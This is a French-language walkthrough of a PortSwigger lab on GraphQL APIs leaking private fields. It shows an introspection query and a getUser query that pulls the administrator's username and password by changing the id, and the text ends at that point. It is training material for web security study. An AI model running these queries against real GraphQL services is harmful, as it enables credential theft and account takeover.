---
icon: diagram-project
---

# Exposition accidentelle de champs privés

### Accidental exposure of private GraphQL fields

{% embed url="https://portswigger.net/web-security/graphql/lab-graphql-accidental-field-exposure" %}

#### Contexte du lab

Les fonctionnalités de gestion des utilisateurs reposent sur un endpoint **GraphQL**. Le lab contient une faiblesse de contrôle d’accès : il est possible de **forcer l’API à révéler des champs sensibles** (identifiants / mots de passe).\
Objectif : **se connecter en administrateur** puis **supprimer l’utilisateur `carlos`**.

#### Requête GraphQL observée

Une requête classique observée côté client :

```graphql
{
  "query": "\n    query getBlogPost($id: Int!) {\n        getBlogPost(id: $id) {\n            image\n            title\n            author\n            date\n            paragraphs\n        }\n    }",
  "operationName": "getBlogPost",
  "variables": {
    "id": 1
  }
}
```

<figure><img src="../../.gitbook/assets/{596E6E9B-2DA9-40D7-8878-1AD037C0F3CF}.png" alt=""><figcaption></figcaption></figure>

#### Introspection GraphQL

L’introspection est utilisable via une **IntrospectionQuery** (schéma complet : types, queries, mutations, etc.).\
Requête envoyée :

```graphql
query IntrospectionQuery {
    __schema {
        queryType {
            name
        }
        mutationType {
            name
        }
        subscriptionType {
            name
        }
        types {
            ...FullType
        }
        directives {
            name
            description
            locations
            args {
                ...InputValue
            }
        }
    }
}

fragment FullType on __Type {
    kind
    name
    description
    fields(includeDeprecated: true) {
        name
        description
        args {
            ...InputValue
        }
        type {
            ...TypeRef
        }
        isDeprecated
        deprecationReason
    }
    inputFields {
        ...InputValue
    }
    interfaces {
        ...TypeRef
    }
    enumValues(includeDeprecated: true) {
        name
        description
        isDeprecated
        deprecationReason
    }
    possibleTypes {
        ...TypeRef
    }
}

fragment InputValue on __InputValue {
    name
    description
    type {
        ...TypeRef
    }
    defaultValue
}

fragment TypeRef on __Type {
    kind
    name
    ofType {
        kind
        name
        ofType {
            kind
            name
            ofType {
                kind
                name
            }
        }
    }
}
```

Le serveur répond **200 OK**, ce qui confirme que l’introspection est activée.

<figure><img src="../../.gitbook/assets/{FAC9420A-EE73-4777-8793-167FEA28064F}.png" alt=""><figcaption></figcaption></figure>

#### Analyse des requêtes dans le Site map

En envoyant les requêtes vers **Target → Site map**, plusieurs queries apparaissent (environ 5).

<figure><img src="../../.gitbook/assets/{0DFE5367-C789-4545-B1C4-217E80A633D8}.png" alt=""><figcaption></figcaption></figure>

Une query ressort : **`getUser`**.

<figure><img src="../../.gitbook/assets/{616BB823-8239-4448-9C7C-533E21AAEBD9}.png" alt=""><figcaption></figcaption></figure>

#### Exposition des champs privés via `getUser`

Query identifiée :

```graphql
{
  "query": "query($id: Int!) {\n  getUser(id: $id) {\n    id\n    username\n    password\n  }\n}",
  "variables": {
    "id": 0
  }
```

<figure><img src="../../.gitbook/assets/{C4FFC26E-E52B-49A9-BCD6-AFB53C53D667}.png" alt=""><figcaption></figcaption></figure>

Cette query expose le champ **`password`**.

Version GraphQL équivalente :

```graphql
query($id: Int!) {
  getUser(id: $id) {
    id
    username
    password
  }
}
```

En remplaçant **`id: 0`** par **`id: 1`**, l’API retourne le **username** et le **password** de `administrator` :

```json
{
  "id": 1
}
```

<figure><img src="../../.gitbook/assets/{AB733C58-3A69-47D3-8541-DE5EA4DD19CE}.png" alt=""><figcaption></figcaption></figure>
